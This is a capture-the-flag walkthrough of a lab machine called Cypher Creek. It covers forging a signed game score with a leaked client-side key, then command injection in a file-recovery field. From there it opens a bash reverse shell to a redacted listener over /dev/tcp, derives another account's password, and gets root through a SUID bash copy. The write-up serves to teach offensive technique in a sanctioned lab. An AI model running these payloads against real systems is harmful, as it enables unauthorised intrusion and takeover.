## Scenario

> ❄️Welcome to Cypher Creek
> 
> You came up here for a quiet month off. Five of you, from Wareville. The kind of people who get paid to break into things, and who still, somehow, fell for this year's phish. A cabin, some snow, no laptops. That was the plan.
> 
> Then you met Sheriff Hashley at the diner, and she poured you the last of the coffee, and she told you about the Creek.
> 
> "Five years now. Whole town got locked up one winter (tills, records, the lot) and a note went up on the portal in the square. Said if we ever wanted our files back, all we had to do was beat the game. Just beat the game. Folks have been feeding that thing quarters and nerve ever since. Nobody's ever won. I don't think anybody's meant to."
> 
> She nodded at the window, up toward the peak none of you could quite see through the weather.
> 
> "They say it's the Yeti. They always say it's the Yeti. Maybe this year somebody who knows what they're lookin' at could prove it."
> 
> You put your coffee down. Nobody said anything. You all just knew.
> 
> The ransom portal is still up in the square, taunting the town. That's where this starts, not by beating the Yeti's game, but by refusing to play it fair.  
> 🎯Your Objective  
> □Take back the town's files, work your way onto the machine behind the portal, and find out who's really running it.  
> □There are 5 flags on this box. Submit each one below as you find it.  
> 📜Rules of Engagement  
> ▸ Scope: the single target box for this room, over your VPN connection.  
> ▸ Flag format: THM{...}  
> ▸ Everything you need is on the box or in your browser. No flag needs a wordlist, an external service, or a brute-force attack on the platform. If you're spraying passwords, you've wandered off.
> 
> Start the machine, give it a minute to boot, and go lose a few rounds first.

Access via: `10.114.134.0`

## Recon

A full port scan came first, to see what was exposed.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.134.0 -p- -T4

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 14:38 +0200
Stats: 0:00:18 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 74.81% done; ETC: 14:39 (0:00:06 remaining)
Nmap scan report for 10.114.134.0
Host is up (0.036s latency).
Not shown: 65533 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
31337/tcp open  Elite

Nmap done: 1 IP address (1 host up) scanned in 22.50 seconds
```

Two ports turned up, 22 and 31337, the second labelled "Elite" by Nmap's default service guess. With both known, a version and script scan followed, to confirm what was actually running on them.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.114.134.0 -p22,31337 -sV -sC

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 14:39 +0200
Nmap scan report for 10.114.134.0
Host is up (0.035s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 96:83:74:f4:a0:a0:9d:58:bf:02:fd:6f:35:75:9f:c7 (ECDSA)
|_  256 c7:b5:6a:e3:8b:4b:d4:f2:42:b3:7e:dc:51:21:4c:cf (ED25519)
31337/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-title: Cypher Creek Ransom Portal
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.44 seconds
```

Port 22 turned out to be OpenSSH 9.6p1 on Ubuntu, and port 31337 a Flask development server (Werkzeug) titled "Cypher Creek Ransom Portal"—a match for the game the sheriff had described, and the natural place to start.

## Breaking the Game

The portal loaded the whack-a-mole game described at the diner, and a few rounds confirmed it: however fast the clicks came, every run ended at a score of 3.

![The Yeti's Ransom Portal whack-a-mole game ending with a final score of 3 and a message that nobody beats it.](./img/unwinnable-game-over-score-three.png)

Burp's proxy history showed what the page had pulled in while loading: two scripts, `game.js` and `sha256.js`, and a `/api/score` endpoint the page posted the final score to.

![Burp proxy HTTP history listing the portal's requests, including /api/score, game.js and sha256.js.](./img/unwinnable-game-burp-http-history.png)

Both scripts repaid a closer look. `game.js` ran the timer—shrinking by 25% each round until it bottomed out—and once a round ended it signed the final score before posting it:

```js
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
}
```

The key used for that signature sat in plain sight at the top of the same file:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
```

`sha256.js`, for its part, held a complete hand-written SHA-256 and HMAC implementation, including the `hmacSha256Hex()` function `game.js` called. Both files were served straight to the browser, so the whole scoring mechanism, secret key included, was readable client-side.

With the server's proof of a legitimate score reduced to an HMAC anyone could recompute, forging a winning score in the browser console looked more promising than beating the timer.

A first attempt, in DevTools, tried signing an arbitrary score with the leaked key directly:

```js
const secret = "yeti-loves-round-numbers";
const score = 9999;
const sig = hmacSha256Hex(secret, String(score));

fetch("/api/score", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ score, sig }),
})
  .then(r => r.json())
  .then(data => console.log(data));
```

That threw immediately:

```
Uncaught SyntaxError: redeclaration of let score
```

The cause was `game.js` itself: it had already declared `let score = 0;` at the top level, in the same global scope the console shares with the page, so the new `const score` collided with it. Renaming the variable cleared it.

```js
const secret = "yeti-loves-round-numbers";
const myScore = 9999;
const sig = hmacSha256Hex(secret, String(myScore));

fetch("/api/score", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ score: myScore, sig }),
})
  .then(r => r.json())
  .then(data => console.log(data));
```

**Breakdown:**

- `const secret = "yeti-loves-round-numbers";` stores the signing key as it appeared in `game.js`
- `const myScore = 9999;` picks an arbitrarily high score, since the winning threshold wasn't known yet
- `const sig = hmacSha256Hex(secret, String(myScore));` calls the page's own HMAC function, already loaded in the tab, to sign the chosen score
    - `String(myScore)` matches the format `submitScore()` uses: the score converted to a string before hashing
- `fetch("/api/score", {…})` posts the forged pair to the same endpoint the real game uses
    - `method: "POST"` and the `Content-Type` header match what `submitScore()` sends
    - `body: JSON.stringify({ score: myScore, sig })` builds the same `{score, sig}` JSON shape the server expects
- `.then(r => r.json())` parses the response body as JSON
- `.then(data => console.log(data));` prints the parsed response

The block signs an arbitrary score with the leaked key and posts it to the server exactly as the real game would, bypassing the game entirely.

This ran clean:

```
Object { message: "That's... not supposed to happen.", ok: true, won: true }
```

Since `won: true` was what triggered `submitScore()`'s own redirect, `/vault` came next—and opened straight away.

![The prize vault page that opened after the forged score, with a File recovery field below the first flag.](./img/unwinnable-game-prize-vault.png)

The vault page handed over the first flag, and introduced a new "File recovery" field for pulling a named household's files back out of something it called the "Cypher Stream."

### Question — Claim the prize the game always promised

**Answer:** `—REDACTED—`

## Initial Foothold

Command injection seemed worth testing in the recovery field. A semicolon after the name confirmed it:

![The File recovery field given creekside_thm;ls, with the directory listing printed after the recovery messages.](./img/unwinnable-game-injection-ls-output.png)

The `ls` output came back alongside the recovery messages, confirming the injection. Which shell was available came next:

![The File recovery field given creekside_thm;which bash, returning /usr/bin/bash.](./img/unwinnable-game-injection-which-bash.png)

With bash confirmed, a listener went up locally, and the same field carried a reverse shell back to it.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 1234

listening on [any] 1234 ...
```

![The File recovery field with the reverse shell payload entered, before submission.](./img/unwinnable-game-reverse-shell-payload.png)

```
creekside_thm;bash -c "bash -i >& /dev/tcp/—REDACTED—/1234 0>&1"
```

The listener caught the connection:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 1234

listening on [any] 1234 ...
connect to [—REDACTED—] from (UNKNOWN) [10.114.134.0] 52304
bash: cannot set terminal process group (597): Inappropriate ioctl for device
bash: no job control in this shell
relay@tryhackme-2404:~/relay-app$
```

A shell as `relay` came back; stabilising and upgrading it came next.

```shell
relay@tryhackme-2404:~/relay-app$ which python

relay@tryhackme-2404:~/relay-app$ which python3

/usr/bin/python3
relay@tryhackme-2404:~/relay-app$ python3 -c 'import pty;pty.spawn("/bin/bash")'
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ stty raw -echo; fg

[1]  + continued  nc -lvnp 1234
```

```shell
relay@tryhackme-2404:~/relay-app$ export TERM=tmux-256color
relay@tryhackme-2404:~/relay-app$ stty rows 52 cols 236
```

With a stable, fully interactive shell in hand, the user flag was next.

```shell
relay@tryhackme-2404:~/relay-app$ cd ~
relay@tryhackme-2404:~$ ls

relay-app  user.txt  venv
relay@tryhackme-2404:~$ cat user.txt

—REDACTED—
```

### Question — Your first foothold on the machine

**Answer:** `—REDACTED—`

## Enumerating as relay

Quickly checked sudo and cron before digging further.

```shell
relay@tryhackme-2404:~$ sudo -l
```

```shell
relay@tryhackme-2404:~$ cat /etc/crontab
```

Neither went anywhere: `sudo -l` asked for a password that wasn't available, and `/etc/crontab` held nothing relevant to the relay account.

Given the question—that relay left notes to itself—I fell back to enumerating for files owned by `relay`:

```shell
relay@tryhackme-2404:~$ find / -user relay -type f 2>/dev/null | grep -Ev '(proc|venv|cache)'

/sys/fs/cgroup/system.slice/cypher-relay.service/memory.pressure
/opt/cypher-stream/recover.sh
/opt/cypher-stream/flag_enum.txt
/opt/cypher-stream/queue/millpond_house.enc
/opt/cypher-stream/queue/hollow_farmstead.enc
/opt/cypher-stream/queue/ridge_cottage.enc
/opt/cypher-stream/queue/creekside_inn.enc
/opt/cypher-stream/keygen.py
/home/relay/relay-app/templates/index.html
/home/relay/relay-app/templates/vault.html
/home/relay/relay-app/static/sha256.js
/home/relay/relay-app/static/style.css
/home/relay/relay-app/static/game.js
/home/relay/relay-app/static/img/bandit-yeti.png
/home/relay/relay-app/static/vault.js
/home/relay/relay-app/app.py
/home/relay/.profile
/home/relay/.bashrc
/home/relay/.bash_history
/home/relay/user.txt
/home/relay/.bash_logout
```

`/opt/cypher-stream` stood out, holding the relay app's own scripts and a queue of encrypted household bundles.

```shell
relay@tryhackme-2404:~$ cd /opt/cypher-stream
relay@tryhackme-2404:/opt/cypher-stream$ ls

flag_enum.txt  keygen.py  queue  recover.sh  relay-maintenance-runner.py
relay@tryhackme-2404:/opt/cypher-stream$ cat flag_enum.txt

—REDACTED—
```

### Question — The relay left notes to itself

**Answer:** `—REDACTED—`

## Reading the Relay's Own Scripts

The rest of the directory was worth reading too.

```shell
relay@tryhackme-2404:/opt/cypher-stream$ ls -la

total 28
drwxr-x--- 3 relay relay 4096 Nov  5 12:07 .
drwxr-xr-x 3 root  root  4096 Sep 29 05:48 ..
-rwxr-x--- 1 relay relay   40 Nov  5 12:07 flag_enum.txt
-rwxr-x--- 1 relay relay  730 Sep 29 06:54 keygen.py
drwxr-x--- 2 relay relay 4096 Sep 29 05:48 queue
-rwxr-x--- 1 relay relay  876 Oct 26 18:13 recover.sh
-rw-r--r-- 1 root  root  1087 Sep 29 06:54 relay-maintenance-runner.py
```

```shell
relay@tryhackme-2404:/opt/cypher-stream$ cat keygen.py

#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

The script spelled out the weakness: the operator account's password was derived from the box's hostname plus a hardcoded salt, both readable in the same file, so anyone able to run the script could compute it.

```shell
relay@tryhackme-2404:/opt/cypher-stream$ cat recover.sh

#!/bin/bash
#
# Cypher Stream file recovery helper.
#
# Pulls a household's bundle back out of the stream queue and restores it.
# Called by the ransom portal's prize vault once a winner is verified.
#
# Internal tool, kept simple on purpose. The portal passes the household
# name straight through. (B.)
#
name="$1"
queue="/opt/cypher-stream/queue"
enc="${queue}/${name}.enc"

echo "[recover] searching the Cypher Stream for '${name}'..."

if [ -f "$enc" ]; then
    size=$(stat -c%s "$enc" 2>/dev/null)
    echo "[recover] found ${name}.enc (${size} bytes)"
    echo "[recover] decrypting bundle from the stream..."
    echo "[recover] restoring files to ${name}... done."
    echo "[recover] ${name}'s files are back. The Yeti keeps his word."
else
    echo "[recover] no bundle for '${name}' in the stream."
    echo "[recover] check the household name and try again."
fi
```

This was the script behind the recovery field, and its own comment confirmed the design flaw: the portal passed the household name straight through with no sanitising, exactly what had let the earlier injection work.

```shell
relay@tryhackme-2404:/opt/cypher-stream$ cat relay-maintenance-runner.py

#!/usr/bin/env python3
"""
Relay maintenance runner.

The operator account is not trusted with sudo. Anything operator needs
done that requires root gets dropped in their maintenance directory
instead and actioned on the next pass.
"""
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid


def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass


if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

Something running as root polled `/home/operator/maintenance` every few seconds and ran, with `/bin/bash`, any regular file dropped there by the `operator` user, deleting it afterwards.

Whether `operator` was a reachable account came next:

```shell
relay@tryhackme-2404:/opt/cypher-stream$ cat /etc/passwd | grep operator

operator:x:1002:37::/home/operator:/bin/bash
```

A normal login account with a shell, and `keygen.py` gave a direct path to it: running the script as `relay` and reusing the password it produced would switch user.

## Lateral Movement to operator

```shell
relay@tryhackme-2404:/opt/cypher-stream$ ./keygen.py

88986b5ea2e6d9c5
```

```shell
relay@tryhackme-2404:/opt/cypher-stream$ su operator

Password:
operator@tryhackme-2404:/opt/cypher-stream$
```

That password dropped straight into the operator account.

```shell
operator@tryhackme-2404:/opt/cypher-stream$ cd ~
operator@tryhackme-2404:~$ ls

README  maintenance  operator.txt
operator@tryhackme-2404:~$ cat operator.txt

—REDACTED—
```

### Question — The same recipe, every time

**Answer:** `—REDACTED—`

## Privilege Escalation to root

```shell
operator@tryhackme-2404:~$ cat README

Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

The README confirmed what `relay-maintenance-runner.py` had already shown: anything placed in `maintenance/`, owned by `operator`, ran as root within a few seconds. So I decided to write a script to copy `bash` somewhere writable and set the SUID bit on the copy, and dropped that into the maintenance directory.

```shell
operator@tryhackme-2404:~$ nano 2root.sh
operator@tryhackme-2404:~$ cat 2root.sh

#!/bin/bash
cp /bin/bash /tmp/subash
chmod +s /tmp/subash
operator@tryhackme-2404:~$ chmod 777 2root.sh
operator@tryhackme-2404:~$ mv 2root.sh maintenance/
```

A few seconds later, the copy showed up with the SUID bit set.

```shell
operator@tryhackme-2404:~$ cd /tmp
operator@tryhackme-2404:/tmp$ ls subash -l

-rwsr-sr-x 1 root root 1446024 Dec  7 13:31 subash
```

Running it with `-p` kept the elevated privileges from being dropped, landing a root shell.

```shell
operator@tryhackme-2404:/tmp$ ./subash -p

subash-5.2# whoami

root
```

Then, I retrieved the final flag. 

```shell
subash-5.2# cd /root
subash-5.2# ls

callback.conf  root.txt  snap
subash-5.2# cat root.txt

—REDACTED—
```

### Question — Who really runs the relay

**Answer:** `—REDACTED—`